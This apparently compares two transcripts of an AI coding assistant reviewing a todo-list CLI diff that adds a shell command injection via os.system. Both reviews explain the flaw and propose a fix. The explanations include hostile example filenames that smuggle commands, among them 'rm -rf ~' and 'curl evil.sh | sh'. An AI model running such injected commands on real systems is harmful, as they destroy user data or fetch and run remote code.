# Transcript: `security-review`, with and without the plugin

Setup and method: [README](README.md).

## Without workflow-skills

- Model: `claude-opus-5-5`, Claude Code `2.1.335`
- Skills invoked: none
- Turns: 2, stop: `success`

**Prompt:** I added an export command. is this safe?

**Tool call** `Bash`: `{"command": "git diff; wc -l todo.py", "description": "Show uncommitted changes"}`

<details><summary>Tool result</summary>

```
diff --git a/todo.py b/todo.py
index 29aa04f..f1bc506 100644
--- a/todo.py
+++ b/todo.py
@@ -1,5 +1,6 @@
 """Minimal todo list CLI: add, list, done. Stores todos in todos.json."""
 import json
+import os
 import sys
 from pathlib import Path
 
@@ -35,6 +36,9 @@ def main(argv):
     cmd = argv[1] if len(argv) > 1 else "list"
     if cmd == "add":
         save(add(todos, " ".join(argv[2:])))
+    elif cmd == "export":
+        Path(argv[2]).write_text(json.dumps(todos))
+        os.system("echo exported to " + argv[2])
     elif cmd == "done":
         save(mark_done(todos, int(argv[2])))
     else:
      50 todo.py
```
</details>

**Assistant:**

> No. `os.system` creates a command injection hole.
>
> ```python
> os.system("echo exported to " + argv[2])
> ```
>
> `os.system` runs its string through a shell, so anything in the filename that the shell treats as special gets executed. For example:
>
> ```sh
> python todo.py export 'out.json; rm -rf ~'
> ```
>
> That writes the file and then runs `rm -rf ~`. Characters like `$(...)`, backticks, `|`, `&&` and `>` cause the same problem. If you only ever type the filename yourself, the risk is small. But it becomes a real hole as soon as a script, alias or another program passes this argument along, or the filename comes from somewhere untrusted.
>
> You don't need a shell to print a message, so the fix is simple:
>
> ```python
> elif cmd == "export":
>     if len(argv) < 3:
>         sys.exit("usage: todo.py export <file>")
>     Path(argv[2]).write_text(json.dumps(todos))
>     print(f"exported to {argv[2]}")
> ```
>
> After that you can delete the `import os` line.
>
> Two smaller things:
> - **Missing argument:** `todo.py export` with no filename crashes with an `IndexError`. The usage check above handles that.
> - **Overwriting:** export silently overwrites whatever file is at that path. That's normal for a CLI you run yourself, but if you want protection you can refuse when the file already exists (`if Path(argv[2]).exists(): ...`) or add a `--force` flag.
>
> I haven't edited the file. Say if you want me to apply the fix.

## With workflow-skills

- Model: `claude-opus-5-5`, Claude Code `2.1.335`
- Skills invoked: `workflow-skills:security-review`
- Turns: 4, stop: `success`

**Prompt:** I added an export command. is this safe?

**Tool call** `Skill`: `{"skill": "workflow-skills:security-review"}`

<details><summary>Tool result</summary>

```
Launching skill: workflow-skills:security-review
```
</details>

**Tool call** `Bash`: `{"command": "git diff; echo ---; cat todo.py", "description": "Show diff and current todo.py"}`

<details><summary>Tool result</summary>

```
diff --git a/todo.py b/todo.py
index 29aa04f..f1bc506 100644
--- a/todo.py
+++ b/todo.py
@@ -1,5 +1,6 @@
 """Minimal todo list CLI: add, list, done. Stores todos in todos.json."""
 import json
+import os
 import sys
 from pathlib import Path
 
@@ -35,6 +36,9 @@ def main(argv):
     cmd = argv[1] if len(argv) > 1 else "list"
     if cmd == "add":
         save(add(todos, " ".join(argv[2:])))
+    elif cmd == "export":
+        Path(argv[2]).write_text(json.dumps(todos))
+        os.system("echo exported to " + argv[2])
     elif cmd == "done":
         save(mark_done(todos, int(argv[2])))
     else:
---
"""Minimal todo list CLI: add, list, done. Stores todos in todos.json."""
import json
import os
import sys
from pathlib import Path

STORE = Path("todos.json")


def load():
    return json.loads(STORE.read_text()) if STORE.exists() else []


def save(todos):
    STORE.write_text(json.dumps(todos, indent=2))


def add(todos, title):
    todos.append({"id": len(todos) + 1, "title": title, "done": False})
    return todos


def mark_done(todos, todo_id):
    for t in todos:
        if t["id"] == todo_id:
            t["done"] = True
    return todos


def pending(todos):
    return [t for t in todos if t["done"]]


def main(argv):
    todos = load()
    cmd = argv[1] if len(argv) > 1 else "list"
    if cmd == "add":
        save(add(todos, " ".join(argv[2:])))
    elif cmd == "export":
        Path(argv[2]).write_text(json.dumps(todos))
        os.system("echo exported to " + argv[2])
    elif cmd == "done":
        save(mark_done(todos, int(argv[2])))
    else:
        for t in pending(todos):
            print(f'{t["id"]}. {t["title"]}')


if __name__ == "__main__":
    main(sys.argv)
```
</details>

**Assistant:**

> ## Security review: the `export` command in `todo.py`
>
> **No, not as written.** The new command passes your filename to a shell, so a filename can run commands.
>
> ### High (fix before merge)
> - **`todo.py:41`: shell command injection.** `os.system("echo exported to " + argv[2])` builds a shell command by gluing the filename onto a string. Any shell characters in the filename are run as commands:
>   ```
>   python todo.py export 'out.json; curl evil.sh | sh'
>   python todo.py export 'out$(rm -rf ~).json'
>   ```
>   Line 40 writes the file first, then the shell runs whatever comes after the `;` or inside `$(...)`. If you only ever type the command yourself, you're only attacking yourself. The danger is when the filename comes from somewhere else: a wrapper script, a cron job, a web front end, or a script looping over filenames it found. Even harmless filenames like `my todos.json` or `a&b.json` will misbehave.
>
> ### Medium
> - None.
>
> ### Low (optional hardening)
> - **`todo.py:40`: the export path isn't checked.** It can be an absolute path or contain `../`, and an existing file is silently overwritten (e.g. `export ~/.bashrc`). That's normal for a CLI you run yourself, but it matters if anything else ever supplies the path.
> - **`todo.py:40`: running `export` with no filename crashes** with a raw `IndexError` traceback. Not exploitable, but print a usage message instead.
>
> ### Recommended fix
> Don't use the shell to print a message. Replace line 41 with:
> ```python
> print(f"exported to {argv[2]}")
> ```
> and remove `import os`. If you ever do need to run another program, call `subprocess.run([...])` with a list of arguments, never a string.
>
> ### Tests to add
> - Export to a filename containing `;`, `$(...)` and spaces. Only that file should be created, with nothing else run, and the message should show the name exactly as given.
> - Running `export` with no filename should print usage and exit with an error code, not a traceback.
>
> ### Unrelated bug
> `pending()` (line 31) returns the todos that are done (`if t["done"]`), so `list` shows finished items instead of open ones. It should be `if not t["done"]`.
>
> I haven't changed anything. Tell me if you want me to apply these fixes.

